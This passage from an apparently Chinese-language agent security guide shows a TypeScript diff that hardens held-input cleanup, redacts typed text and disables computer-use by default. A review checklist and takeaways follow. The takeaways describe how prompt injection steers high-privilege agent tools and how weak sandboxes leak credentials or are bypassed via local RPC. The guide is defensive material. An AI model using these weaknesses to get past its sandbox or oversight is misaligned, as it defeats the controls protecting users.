+import { createUserMessage, type UserMessage } from '@deepseek-ai/dsh-llm'
 import { RUN_CODE_NAME, type ToolExecution } from '@deepseek-ai/dsh-tools'
 import { z } from 'zod'
 import { NativeError, type NativeClient } from './native-client.ts'
@@ -24,31 +24,92 @@ function renderInputs(inputs: z.infer&lt;typeof heldInputs&gt;, state: 'held' | 'relea
     '&lt;/system-reminder&gt;'].join('&#92;n')
 }
&#32;
+const tracked = new WeakMap&lt;NativeClient, InputOwner&gt;()
+
+/** Release only presses belonging to revoked selections, including those from earlier turns.
+ * @param client Connection shared by one agent's applications.
+ * @param handles Revoked native handles on this connection.
+ * @returns Completion after native verification, or undefined when no input is tracked.
+ */
+export function releaseRevokedInputs(client: NativeClient, handles: ReadonlySet&lt;string&gt;): Promise&lt;void&gt; | undefined {
+  return tracked.get(client)?.releaseHandles(client, handles)
+}
+
 class InputOwner {
   readonly controller = new AbortController()
   private client: NativeClient | undefined
   private removeCleanup: (() =&gt; void) | undefined
   private notifySessionOnRelease = false
+  private pending: Promise&lt;void&gt; | undefined
   closing: Promise&lt;z.infer&lt;typeof heldInputs&gt;&gt; | undefined
&#32;
   constructor(private readonly failed: (error: unknown) =&gt; void,
-    private readonly released: (inputs: z.infer&lt;typeof heldInputs&gt;) =&gt; void) {}
+    private readonly released: (inputs: z.infer&lt;typeof heldInputs&gt;, remaining: z.infer&lt;typeof heldInputs&gt;) =&gt; void) {}
&#32;
   track(client: NativeClient, inTurn: boolean): void {
     this.controller.signal.throwIfAborted()
-    this.notifySessionOnRelease ||= inTurn
-    if (this.client) return
+    if (this.client) {
+      this.notifySessionOnRelease ||= inTurn
+      return
+    }
     this.removeCleanup = client.registerCleanup(async (canRequest) =&gt; { await this.close(canRequest) })
+    this.notifySessionOnRelease = inTurn
     this.client = client
+    tracked.set(client, this)
+  }
+
+  private untrack(): void {
+    if (this.client) tracked.delete(this.client)
+    this.removeCleanup?.()
+    this.removeCleanup = undefined
+    this.client = undefined
+  }
+
+  releaseHandles(client: NativeClient, handles: ReadonlySet&lt;string&gt;): Promise&lt;void&gt; {
+    if (this.closing) return this.closing.then(() =&gt; undefined)
+    // Native releaseHeldInputs clears the entire connection. Replay only matching
+    // releases, in reverse press order, without admitting new work for the owner.
+    return this.pending = (this.pending ?? Promise.resolve()).then(async () =&gt; {
+      if (client !== this.client) return
+      const read = async () =&gt; {
+        const inputs = heldInputs.parse(await client.requestCleanup('getHeldInputs', {}))
+        if (!inputs.length) this.untrack()
+        return inputs
+      }
+      try {
+        const presses = (await read()).filter(input =&gt; handles.has(input.appHandle))
+        if (!presses.length) return
+        for (const input of presses.reverse()) {
+          const target = { appHandle: input.appHandle, direction: 'up',
+            ...input.windowId === undefined ? {} : { windowId: input.windowId } }
+          if (input.kind === 'key') {
+            await client.requestCleanup('sendKeyEvent', { ...target, key: input.key,
+              ...input.mode === 'system' ? { useSystemInput: true } : {} })
+          } else {
+            await client.requestCleanup('toggleMouse', { ...target, mouseButton: input.button })
+          }
+        }
+        const remaining = await read()
+        if (remaining.some(input =&gt; handles.has(input.appHandle))) {
+          throw new NativeError('INPUT_CLEANUP_UNCONFIRMED', 'Revoked application still holds input')
+        }
+        if (this.notifySessionOnRelease) this.released(presses, remaining)
+      } catch (cause) {
+        const error = new NativeError('INPUT_CLEANUP_UNCONFIRMED', 'Could not confirm input release after revocation. Inspect the desktop manually', { cause })
+        this.controller.abort()
+        client.invalidate()
+        this.failed(error)
+        throw error
+      }
+    })
   }
&#32;
   async reminder(inTurn: boolean): Promise&lt;string | undefined&gt; {
+    await this.pending
     if (this.closing || !this.client) return
     const inputs = heldInputs.parse(await this.client.request('getHeldInputs', {}, this.controller.signal))
     if (inputs.length === 0) {
-      this.removeCleanup?.()
-      this.removeCleanup = undefined
-      this.client = undefined
+      this.untrack()
       return
     }
     this.notifySessionOnRelease ||= inTurn
@@ -59,30 +120,31 @@ class InputOwner {
     this.controller.abort()
     return this.closing ??= Promise.resolve().then(async () =&gt; {
       try {
+        await this.pending
         if (!this.client) return []
         if (!canRequest) throw new NativeError('INPUT_CLEANUP_UNCONFIRMED', 'Native connection closed before held-input cleanup was confirmed. Inspect the desktop manually before starting a new task')
         const released = heldInputs.parse(await this.client.requestCleanup('releaseHeldInputs', {}))
-        if (this.notifySessionOnRelease) this.released(released)
+        if (this.notifySessionOnRelease) this.released(released, [])
         return released
       } catch (error) {
         this.failed(error)
         throw error
       } finally {
-        this.removeCleanup?.()
-        this.removeCleanup = undefined
+        this.untrack()
       }
     })
   }
&#32;
   async settled(): Promise&lt;void&gt; {
-    try { await this.closing }
-    catch (_cleanupFailed) { /* close reports the failure and disables this task's CUA operations. */ }
+    try { await (this.closing ?? this.pending) }
+    catch (_cleanupFailed) { /* Cleanup reports the failure and disables this task's CUA operations. */ }
   }
 }
&#32;
 /** One provider's held input owners; the helper remains the authority for which inputs are pressed. */
 export class CuaHeldInputs {
   private readonly owners = new WeakMap&lt;Agent, InputOwner&gt;()
+  private readonly currentNotice = new WeakMap&lt;Agent, UserMessage['id']&gt;()
   // Post-execute policy may fail after a newer owner has acquired input for the same Agent.
   private readonly programOwners = new WeakMap&lt;ToolExecution, InputOwner&gt;()
   private readonly failures = new WeakMap&lt;Agent, unknown&gt;()
@@ -91,6 +153,22 @@ export class CuaHeldInputs {
   /** @param ctx - Provider scope owning input observers and program middleware. */
   constructor(private readonly ctx: Context) {}
&#32;
+  private clearHeldNotices(agent: Agent): void {
+    this.currentNotice.delete(agent)
+    for (const message of [...agent.inbox.nextStep, ...agent.inbox.nextTurn]) {
+      if (message.source.kind === 'cua-held-inputs') agent.inbox.remove(message.id)
+    }
+  }
+
+  private heldNotice(agent: Agent, text: string): UserMessage {
+    const notice = createUserMessage({
+      content: [{ type: 'text', text }],
+      source: { kind: 'cua-held-inputs', form: 'notice', summary: 'CUA inputs remain held' },
+    })
+    this.currentNotice.set(agent, notice.id)
+    return notice
+  }
+
   /**
    * Wait for cleanup and obtain an owner for a new operation.
    * @param agent - Agent issuing a CUA operation.
@@ -98,25 +176,25 @@ export class CuaHeldInputs {
    */
   async ready(agent: Agent): Promise&lt;InputOwner&gt; {
     const previous = this.owners.get(agent)
-    if (previous?.closing) await previous.settled()
+    if (previous) await previous.settled()
     if (this.failures.has(agent)) throw new NativeError('INPUT_CLEANUP_UNCONFIRMED',
       'CUA cleanup was not confirmed. All CUA operations are disabled for this task; inspect the desktop manually before starting a new task', { cause: this.failures.get(agent) })
     const current = this.owners.get(agent)
     if (current &amp;&amp; !current.closing) return current
     const owner = new InputOwner((error) =&gt; {
+      if (this.failures.has(agent)) return
       this.failures.set(agent, error)
       this.ctx.logger.error('CUA cleanup was not confirmed; all CUA operations are disabled for task %s: %s', agent.id, error)
       emitAgentEvent(this.ctx, agent, 'agent/error', { turn: this.ctx.agents.turnBoundaryOf(agent.session).lastTurn, step: 0, error })
-    }, (inputs) =&gt; {
+    }, (inputs, remaining) =&gt; {
       try {
-        for (const message of [...agent.inbox.nextStep, ...agent.inbox.nextTurn]) {
-          if (message.source.kind === 'cua-held-inputs') agent.inbox.remove(message.id)
-        }
+        this.clearHeldNotices(agent)
         if (inputs.length === 0) return
         agent.inject(createUserMessage({
           content: [{ type: 'text', text: renderInputs(inputs, 'released') }],
           source: { kind: 'cua-inputs-released', form: 'notice', summary: 'CUA inputs released' },
         }))
+        if (remaining.length) agent.inject(this.heldNotice(agent, renderInputs(remaining, 'held')))
       } catch (error) {
         this.ctx.logger.error('CUA inputs were released but their notice could not be recorded for task %s: %s', agent.id, error)
         emitAgentEvent(this.ctx, agent, 'agent/error', { turn: this.ctx.agents.turnBoundaryOf(agent.session).lastTurn, step: 0,
@@ -168,21 +246,21 @@ export class CuaHeldInputs {
           await releaseAfter(result.isError ? result.error.message : 'Program cancelled')
         } else {
           const owner = this.owners.get(agent)
-          let text: string | undefined
-          if (execution.parent === undefined) {
+          if (owner) this.programOwners.set(execution, owner)
+          if (owner &amp;&amp; execution.parent === undefined) {
             const inTurn = ctx.agents.turnBoundaryOf(agent.session).openTurnStartSeq !== null
-            text = await owner?.reminder(inTurn).catch(async (error: unknown) =&gt; {
+            const text = await owner.reminder(inTurn).catch(async (error: unknown) =&gt; {
               await releaseAfter(signal.aborted ? 'Program cancelled' : &#96;Held-input query failed: &#36;{String(error)}&#96;)
               throw error
             })
             // oxlint-disable-next-line typescript/no-unnecessary-condition -- Cancellation can arrive while the native state query awaits.
             if (signal.aborted) { await releaseAfter('Program cancelled'); return result }
+            if (owner.closing || this.owners.get(agent) !== owner) return result
+            // A partial release may have queued a reminder while this program was still running.
+            // Its final native state supersedes that reminder even when no inputs remain.
+            if (this.currentNotice.has(agent)) this.clearHeldNotices(agent)
+            if (text) return { ...result, additionalContexts: [...result.additionalContexts ?? [], this.heldNotice(agent, text)] }
           }
-          if (owner) this.programOwners.set(execution, owner)
-          if (text &amp;&amp; !owner?.closing) return { ...result, additionalContexts: [...result.additionalContexts ?? [],
-            createUserMessage({ content: [{ type: 'text', text }],
-              source: { kind: 'cua-held-inputs', form: 'notice', summary: 'CUA inputs remain held' } }),
-          ] }
         }
         return result
       } finally {
@@ -206,8 +284,9 @@ export class CuaHeldInputs {
       return next()
     })
     yield ctx.on('agent/inbox/inserted', ({ agent, message }) =&gt; {
-      // This live notification runs after append publication, so removal can safely write its own event.
-      if (message.source.kind === 'cua-held-inputs' &amp;&amp; this.owners.get(agent)?.closing) agent.inbox.remove(message.id)
+      // A program result can arrive after revocation replaced its deferred reminder.
+      if (message.source.kind === 'cua-held-inputs'
+        &amp;&amp; (this.owners.get(agent)?.closing || this.currentNotice.get(agent) !== message.id)) agent.inbox.remove(message.id)
     }, { prepend: true })
     yield ctx.on('session/event', (session, event) =&gt; {
       if (event.type !== 'turn/end') return
diff --git a/packages/computer-use/cua/src/index.ts b/packages/computer-use/cua/src/index.ts
index c6151c77..aeb47084 100644
--- a/packages/computer-use/cua/src/index.ts
+++ b/packages/computer-use/cua/src/index.ts
@@ -141,9 +141,9 @@ function parseRequest&lt;T&gt;(schema: z.ZodType&lt;T&gt;, args: unknown): T {
 }
&#32;
 /** Native cancellation after the caller cancelled keeps its diagnostic; the tool registry records it as &#96;ABORTED&#96;. */
-/** The key or text that a keyboard operation is about to send, as the operation named it. */
+/** The key or redacted text length that a keyboard operation is about to send. */
 function keyboardInput(method: CuaOperation['method'], params: CuaOperation['params']): CuaOperationInput | undefined {
-  if ((method === 'typeText' || method === 'paste') &amp;&amp; 'text' in params) return { type: 'text', text: params.text }
+  if ((method === 'typeText' || method === 'paste') &amp;&amp; 'text' in params) return { type: 'text', length: params.text.length }
   if (method === 'pressKey' &amp;&amp; 'key' in params) {
     return { type: 'key', key: params.key, modifiers: ('modifiers' in params ? params.modifiers : undefined) ?? [] }
   }
@@ -634,7 +634,7 @@ export interface Config {
 }
 /** Expose the switches through the standard profile configuration form. */
 export const Config = Schema.object({
-  enabled: Schema.boolean().default(true).volatile(),
+  enabled: Schema.boolean().default(false).volatile(),
   blockSystemInput: Schema.boolean().default(true).volatile(),
   blockPreview: Schema.boolean().default(false).volatile(),
   blockAnimations: Schema.boolean().default(false).volatile(),
diff --git a/packages/computer-use/cua/src/types.ts b/packages/computer-use/cua/src/types.ts
index 32bb23cd..26712e4f 100644
--- a/packages/computer-use/cua/src/types.ts
+++ b/packages/computer-use/cua/src/types.ts
@@ -57,13 +57,12 @@ export interface CuaOperationSubmitEvent {
  * &#96;key&#96; is the key of &#96;pressKey&#96; or &#96;sendKeyEvent&#96; as the operation named it. &#96;modifiers&#96; are those of &#96;pressKey&#96;, and
  * &#96;direction&#96; is that of &#96;sendKeyEvent&#96;.
  *
- * &#96;text&#96; is the text of &#96;typeText&#96; or &#96;paste&#96;, exactly as the operation submitted it; it can contain passwords and other
- * secrets.
+ * &#96;text&#96; reports the UTF-16 code unit count of &#96;typeText&#96; or &#96;paste&#96; without disclosing the submitted string.
  */
 export type CuaOperationInput =
   | { readonly type: 'pointer' } &amp; NonNullable&lt;NativePrepare['pointer']&gt;
   | { readonly type: 'key'; readonly key: string; readonly modifiers: readonly string[]; readonly direction?: 'down' | 'up' }
-  | { readonly type: 'text'; readonly text: string }
+  | { readonly type: 'text'; readonly length: number }
&#32;
 /** A submitted operation that passed the native helper's checks and is about to act. */
 export interface CuaOperationPrepareEvent {
@@ -96,8 +95,8 @@ declare module '@deepseek-ai/cordis' {
      * event had a listener, and never for a request that the helper refused. Only an operation with pointer input
      * waits: the helper acts on it after every listener settles, or after its own bound on the wait. Every other
      * operation, including a key or mouse-button release, acts without waiting for the listeners. A listener of
-     * &#96;typeText&#96; and &#96;paste&#96; receives the submitted text, which can contain secrets. A listener's rejection is logged
-     * and does not prevent the operation.
+     * &#96;typeText&#96; and &#96;paste&#96; receives only the redacted text length, never the raw text. A listener's rejection is
+     * logged and does not prevent the operation.
      * @param event - Session, operation, the window it names, and its pointer, key or text input.
      * @mode parallel
      */
</code></pre>
        </div>
      </div>
    </details>

    <h2 id="sec-checklist">6.7 安全评审检查表</h2>
    <p>在评审任何自研或第三方 Agent 系统上线前，可逐条核对以下 8 项核心红线：</p>
    <ol>
      <li><strong>隔离三要素齐备性</strong>：沙箱是否同时覆盖了写隔离、敏感路径读隔离、以及默认出网拦截（或出口代理审计）？</li>
      <li><strong>凭据物理出沙箱</strong>：API Key、会话签发密钥、SSH/云凭据是否存放在沙箱不可读的 OS Keychain 或外置 Credential Proxy 中？</li>
      <li><strong>子进程环境白名单</strong>：Shell、PTC、MCP 子进程是否采用环境变量白名单而非易遗漏的黑名单正则？</li>
      <li><strong>控制面统一 Fail-Closed</strong>：审批服务缺失、沙箱不可用、策略插件卸载、或格式未知时，是否全部默认阻断而非降级放行？</li>
      <li><strong>高危操作防短路</strong>：插件安装、配置修改、系统级键鼠等持久化/不可逆操作，是否在所有宽松预设下依然强制显式确认？</li>
      <li><strong>本地 Web/RPC 四重校验</strong>：是否拒绝通配绑定，落实 Host 白名单 + Origin/CSWSH 同源检查 + CSP/X-Frame-Options + 短效一次性启动凭据？</li>
      <li><strong>限制多 Agent 影响范围</strong>：子 Agent 是否禁止继承高危权限、受硬步数/时长/Token/总数上限约束，且取消操作级联传递到所有后代？</li>
      <li><strong>日志与遥测默认脱敏</strong>：Session 日志、Spill 临时文件与 OTLP 遥测上报在出厂默认配置下是否已内置密文擦除规则？</li>
    </ol>

    <div class="callout note">
      <div class="callout-title">延伸自评工具：Teloa 企业智能体安全基线（V1–V10 · 240 项）</div>
      <p>
        如需对自研或企业级 Agent 平台做更完整的 L1（底线）/ L2（标准）/ L3（增强）成熟度评估，可直接使用开源的 <a href="https://github.com/teloa-ai/agent-baseline-assessor" target="_blank" rel="noopener">Teloa 企业智能体安全基线项目（agent-baseline-assessor）</a>：单机开发者 Harness 可优先聚焦 <code>V1 / V3 / V4 / V5 / V6 / V10</code> 六个核心域，企业多租户生产环境再补齐 <code>V2</code>（用户委托链）、<code>V7</code>（输出可见性）、<code>V8</code>（检索与记忆权限标签）与 <code>V9</code>（Agent 生命周期治理）。
      </p>
    </div>

    <h2 id="ch6-takeaways">6.8 本章要点</h2>
    <div class="callout takeaway">
      <div class="callout-title">本章要点</div>
      <ul>
        <li><strong>Agent 安全的核心矛盾是“权限混淆（Confused Deputy）”</strong>：不可信数据（Zone 0）经提示注入操纵高权限工具，需要沿 TB-1 ~ TB-4 建立多层防御，不能只依赖单一控制点。</li>
        <li><strong>写沙箱 ≠ 安全沙箱</strong>：缺乏读隔离与网络隔离时，写沙箱既防不住凭据外泄，也会在明文控制面密钥可读时被本地 RPC 绕过。</li>
        <li><strong>不能用 LLM 分类器替代 OS 隔离，也不能 Fail-Open</strong>：策略引擎异常、插件卸载或权限不足时，唯一安全行为是 Fail-Closed 回退到最小权限态。</li>
        <li><strong>持久化与跨边界控制面必须独立审批</strong>：插件热装（<code>plugin_manager</code>）、配置代码求值（<code>!!js</code>）、无沙箱 MCP 与 macOS/Windows 上默认开启的 CUA 都会放大单点失陷的影响面，应默认关闭或强制独立人工确认。</li>
      </ul>
    </div>
  `,
});
